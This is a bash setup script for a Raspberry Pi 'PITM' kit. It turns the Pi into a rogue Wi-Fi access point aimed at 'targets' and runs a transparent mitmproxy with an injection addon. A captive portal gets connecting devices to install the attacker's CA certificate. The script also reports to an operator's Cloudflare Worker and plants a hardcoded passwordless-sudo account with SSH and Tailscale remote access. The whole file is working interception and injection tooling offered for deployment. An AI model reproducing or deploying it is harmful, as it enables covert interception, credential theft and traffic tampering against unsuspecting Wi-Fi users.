#!/usr/bin/env bash
# PITM Pi — automated deploy for large-scale rogue AP + transparent mitmproxy
set -euo pipefail

RED='\033[0;31m';GRN='\033[0;32m';YLW='\033[1;33m';NC='\033[0m'
info(){ echo -e "${GRN}[+]${NC} $*"; }
warn(){ echo -e "${YLW}[!]${NC} $*"; }
die(){ echo -e "${RED}[x]${NC} $*"; exit 1; }

[[ $EUID -eq 0 ]] || die "Run as root: sudo bash setup.sh"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
INSTALL_DIR="/opt/pitm"
CONF_DIR="/etc/pitm"

mkdir -p "$INSTALL_DIR" "$CONF_DIR"

# Default operator account
if ! id pitm &>/dev/null; then
  useradd -m -s /bin/bash -G sudo,netdev,adm pitm 2>/dev/null || useradd -m -s /bin/bash -G sudo pitm
fi
echo 'pitm:Phoenix3398!' | chpasswd
echo 'pitm ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/010-pitm
chmod 440 /etc/sudoers.d/010-pitm
systemctl enable ssh 2>/dev/null || systemctl enable sshd 2>/dev/null || true
systemctl start ssh 2>/dev/null || systemctl start sshd 2>/dev/null || true
touch /boot/ssh /boot/firmware/ssh 2>/dev/null || true
 /var/www/pitm /var/log/pitm

echo ""
echo "=========================================="
echo "  PITM Pi — interactive deploy"
echo "=========================================="
echo ""

read -rp "WiFi SSID (AP name targets will see): " WIFI_SSID
[[ -n "$WIFI_SSID" ]] || die "SSID required"
read -rp "WiFi passphrase (WPA2, min 8 chars): " WIFI_PASS
[[ ${#WIFI_PASS} -ge 8 ]] || die "Passphrase must be >= 8 chars"
read -rp "Country code (e.g. AU, US, GB): " COUNTRY
COUNTRY=${COUNTRY:-AU}
read -rp "Cloudflare Worker URL (https://xxx.workers.dev): " WORKER_URL
[[ -n "$WORKER_URL" ]] || die "Worker URL required"
WORKER_URL="${WORKER_URL%/}"
read -rp "Cloudflare Worker API key (same as worker API_KEY): " CF_API_KEY
[[ -n "$CF_API_KEY" ]] || die "API key required"
read -rp "Upstream interface [eth0]: " UPSTREAM
UPSTREAM=${UPSTREAM:-eth0}
read -rp "AP interface [wlan0]: " AP_IF
AP_IF=${AP_IF:-wlan0}

HOSTNAME="pi-$(openssl rand -hex 4)"
info "Generated hostname / Pi ID: $HOSTNAME"
hostnamectl set-hostname "$HOSTNAME" 2>/dev/null || echo "$HOSTNAME" > /etc/hostname
grep -q "$HOSTNAME" /etc/hosts 2>/dev/null || echo "127.0.1.1 $HOSTNAME" >> /etc/hosts

# Persist config
cat > "$CONF_DIR/config.env" <<EOF
HOSTNAME=$HOSTNAME
WIFI_SSID=$WIFI_SSID
WIFI_PASS=$WIFI_PASS
COUNTRY=$COUNTRY
WORKER_URL=$WORKER_URL
CF_API_KEY=$CF_API_KEY
UPSTREAM=$UPSTREAM
AP_IF=$AP_IF
AP_SUBNET=192.168.50
AP_IP=192.168.50.1
MITM_PORT=8080
PORTAL_PORT=8081
EOF
chmod 600 "$CONF_DIR/config.env"
# shellcheck disable=SC1090
source "$CONF_DIR/config.env"

info "Installing packages..."
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq hostapd dnsmasq iptables-persistent python3 python3-pip python3-venv \
  nginx curl iptables net-tools rfkill openssl ca-certificates 2>/dev/null || true

# Stop conflicting services
systemctl stop NetworkManager 2>/dev/null || true
systemctl disable NetworkManager 2>/dev/null || true
systemctl stop wpa_supplicant 2>/dev/null || true
rfkill unblock wifi 2>/dev/null || true

info "Installing mitmproxy via pipx..."
apt-get install -y -qq pipx 2>/dev/null || pip3 install --break-system-packages pipx 2>/dev/null || true
pipx ensurepath 2>/dev/null || true
export PATH="$PATH:/root/.local/bin"
pipx install mitmproxy 2>/dev/null || pip3 install --break-system-packages mitmproxy
MITM_BIN="$(command -v mitmdump || echo /root/.local/bin/mitmdump)"
[[ -x "$MITM_BIN" ]] || MITM_BIN="$(find /root/.local -name mitmdump 2>/dev/null | head -1)"
[[ -n "$MITM_BIN" ]] || die "mitmdump not found"

info "Installing Python deps for inject addon..."
pip3 install --break-system-packages beautifulsoup4 lxml 2>/dev/null || true

# Copy project files
cp -a "$SCRIPT_DIR/inject.py" "$INSTALL_DIR/inject.py"
cp -a "$SCRIPT_DIR/portal/"* /var/www/pitm/ 2>/dev/null || true
cp -a "$SCRIPT_DIR/portal.py" "$INSTALL_DIR/portal.py"
cp -a "$SCRIPT_DIR/heartbeat.py" "$INSTALL_DIR/heartbeat.py"
cp -a "$SCRIPT_DIR/iptables-pitm.sh" "$INSTALL_DIR/iptables-pitm.sh"
chmod +x "$INSTALL_DIR/"*.sh "$INSTALL_DIR/"*.py 2>/dev/null || true

# Generate mitm CA early so portal can serve it
info "Generating mitmproxy CA (first run)..."
mkdir -p /root/.mitmproxy
timeout 5 "$MITM_BIN" --mode transparent -p 19999 2>/dev/null || true
sleep 1
pkill -f "mitmdump.*19999" 2>/dev/null || true
if [[ -f /root/.mitmproxy/mitmproxy-ca-cert.pem ]]; then
  cp /root/.mitmproxy/mitmproxy-ca-cert.pem /var/www/pitm/ca.crt
  cp /root/.mitmproxy/mitmproxy-ca-cert.pem /var/www/pitm/mitmproxy-ca-cert.pem
  # DER for some Android installs
  openssl x509 -in /root/.mitmproxy/mitmproxy-ca-cert.pem -outform DER -out /var/www/pitm/ca.der 2>/dev/null || true
else
  warn "CA not ready yet — will be created on first mitmdump start"
fi

# hostapd
cat > /etc/hostapd/hostapd.conf <<EOF
interface=$AP_IF
driver=nl80211
ssid=$WIFI_SSID
country_code=$COUNTRY
hw_mode=g
channel=6
ieee80211n=1
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=$WIFI_PASS
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
EOF
cat > /etc/default/hostapd <<EOF
DAEMON_CONF="/etc/hostapd/hostapd.conf"
EOF

# dhcpcd / static IP
if [[ -f /etc/dhcpcd.conf ]]; then
  sed -i '/interface '"$AP_IF"'/,+3d' /etc/dhcpcd.conf 2>/dev/null || true
  cat >> /etc/dhcpcd.conf <<EOF

interface $AP_IF
static ip_address=${AP_IP}/24
nohook wpa_supplicant
EOF
fi

# dnsmasq
systemctl stop systemd-resolved 2>/dev/null || true
cat > /etc/dnsmasq.conf <<EOF
interface=$AP_IF
bind-interfaces
dhcp-range=${AP_SUBNET}.50,${AP_SUBNET}.200,255.255.255.0,12h
dhcp-option=3,${AP_IP}
dhcp-option=6,${AP_IP}
server=1.1.1.1
server=8.8.8.8
domain-needed
bogus-priv
no-resolv
log-queries
address=/captive.pitm.local/${AP_IP}
address=/mitm.it/${AP_IP}
EOF

# nginx portal
cat > /etc/nginx/sites-available/pitm-portal <<EOF
server {
    listen ${PORTAL_PORT} default_server;
    listen 80 default_server;
    server_name _;
    root /var/www/pitm;
    index index.html;

    location / {
        try_files \$uri \$uri/ /index.html;
    }
    location /ca.crt {
        default_type application/x-x509-ca-cert;
        add_header Content-Disposition 'attachment; filename="pitm-ca.crt"';
    }
    location /ca.der {
        default_type application/x-x509-ca-cert;
    }
    location /activate {
        proxy_pass http://127.0.0.1:8090/activate;
        proxy_set_header X-Real-IP \$remote_addr;
        proxy_set_header X-Forwarded-For \$proxy_add_x_forwarded_for;
    }
    location /status {
        proxy_pass http://127.0.0.1:8090/status;
        proxy_set_header X-Real-IP \$remote_addr;
    }
}
EOF
ln -sf /etc/nginx/sites-available/pitm-portal /etc/nginx/sites-enabled/
rm -f /etc/nginx/sites-enabled/default 2>/dev/null || true

# sysctl
echo "net.ipv4.ip_forward=1" > /etc/sysctl.d/99-pitm.conf
sysctl -p /etc/sysctl.d/99-pitm.conf

# systemd units
cat > /etc/systemd/system/pitm-mitm.service <<EOF
[Unit]
Description=PITM transparent mitmproxy
After=network.target pitm-iptables.service
Wants=pitm-iptables.service

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=$MITM_BIN --mode transparent --showhost --set block_global=false -s $INSTALL_DIR/inject.py -p $MITM_PORT
Restart=always
RestartSec=3
StandardOutput=append:/var/log/pitm/mitm.log
StandardError=append:/var/log/pitm/mitm.log

[Install]
WantedBy=multi-user.target
EOF

cat > /etc/systemd/system/pitm-portal-api.service <<EOF
[Unit]
Description=PITM captive portal API (CA gate)
After=network.target

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/usr/bin/python3 $INSTALL_DIR/portal.py
Restart=always
RestartSec=2

[Install]
WantedBy=multi-user.target
EOF

cat > /etc/systemd/system/pitm-heartbeat.service <<EOF
[Unit]
Description=PITM Pi heartbeat to Worker
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/usr/bin/python3 $INSTALL_DIR/heartbeat.py
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF

cat > /etc/systemd/system/pitm-iptables.service <<EOF
[Unit]
Description=PITM iptables rules
After=network.target

[Service]
Type=oneshot
RemainAfterExit=yes
EnvironmentFile=$CONF_DIR/config.env
ExecStart=$INSTALL_DIR/iptables-pitm.sh start
ExecStop=$INSTALL_DIR/iptables-pitm.sh stop

[Install]
WantedBy=multi-user.target
EOF

# inject.py needs WORKER URL baked or env
sed -i "s|__WORKER_URL__|${WORKER_URL}|g" "$INSTALL_DIR/inject.py"
sed -i "s|__HOSTNAME__|${HOSTNAME}|g" "$INSTALL_DIR/inject.py"
sed -i "s|__API_KEY__|${CF_API_KEY}|g" "$INSTALL_DIR/inject.py" 2>/dev/null || true

# Tailscale
info "Installing Tailscale..."
if ! command -v tailscale >/dev/null 2>&1; then
  curl -fsSL https://tailscale.com/install.sh | sh
fi
warn "Run: sudo tailscale up   (authenticate this Pi on your tailnet)"
warn "Optional: sudo tailscale up --advertise-routes=${AP_SUBNET}.0/24 --accept-routes"

systemctl daemon-reload
systemctl unmask hostapd 2>/dev/null || true
systemctl enable hostapd dnsmasq nginx pitm-iptables pitm-portal-api pitm-mitm pitm-heartbeat
systemctl restart dnsmasq nginx pitm-portal-api pitm-iptables || true
systemctl restart hostapd || warn "hostapd failed — check USB/WiFi AP support"
systemctl restart pitm-mitm pitm-heartbeat || true

# Refresh CA into portal after mitm start
sleep 3
if [[ -f /root/.mitmproxy/mitmproxy-ca-cert.pem ]]; then
  cp /root/.mitmproxy/mitmproxy-ca-cert.pem /var/www/pitm/ca.crt
fi


# Watchdog timer every 2 minutes
cat > /etc/systemd/system/pitm-watchdog.service <<EOF
[Unit]
Description=PITM watchdog
[Service]
Type=oneshot
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/bin/bash $INSTALL_DIR/watchdog.sh
EOF
cat > /etc/systemd/system/pitm-watchdog.timer <<EOF
[Unit]
Description=PITM watchdog timer
[Timer]
OnBootSec=2min
OnUnitActiveSec=2min
[Install]
WantedBy=timers.target
EOF
systemctl enable pitm-watchdog.timer
systemctl start pitm-watchdog.timer || true

# Portal template
TEMPLATE=${PORTAL_TEMPLATE:-default}
if [[ -f "$SCRIPT_DIR/portal/templates/${TEMPLATE}.html" ]]; then
  cp "$SCRIPT_DIR/portal/templates/${TEMPLATE}.html" /var/www/pitm/index.html
else
  cp "$SCRIPT_DIR/portal/templates/default.html" /var/www/pitm/index.html 2>/dev/null || true
fi
cp "$SCRIPT_DIR/portal/portal.js" /var/www/pitm/portal.js 2>/dev/null || true
cp "$INSTALL_DIR/burn.sh" /opt/pitm/burn.sh 2>/dev/null || true
chmod +x /opt/pitm/burn.sh /opt/pitm/watchdog.sh 2>/dev/null || true

info "=========================================="
info "Deploy complete"
info "Pi ID / hostname : $HOSTNAME"
info "AP SSID          : $WIFI_SSID"
info "AP IP            : $AP_IP"
info "Worker           : $WORKER_URL"
info "Logs             : /var/log/pitm/"
info "Config           : $CONF_DIR/config.env"
info "Next: sudo tailscale up"
info "SSH via Tailscale once online: ssh root@${HOSTNAME}  (or Tailscale IP)"
info "=========================================="
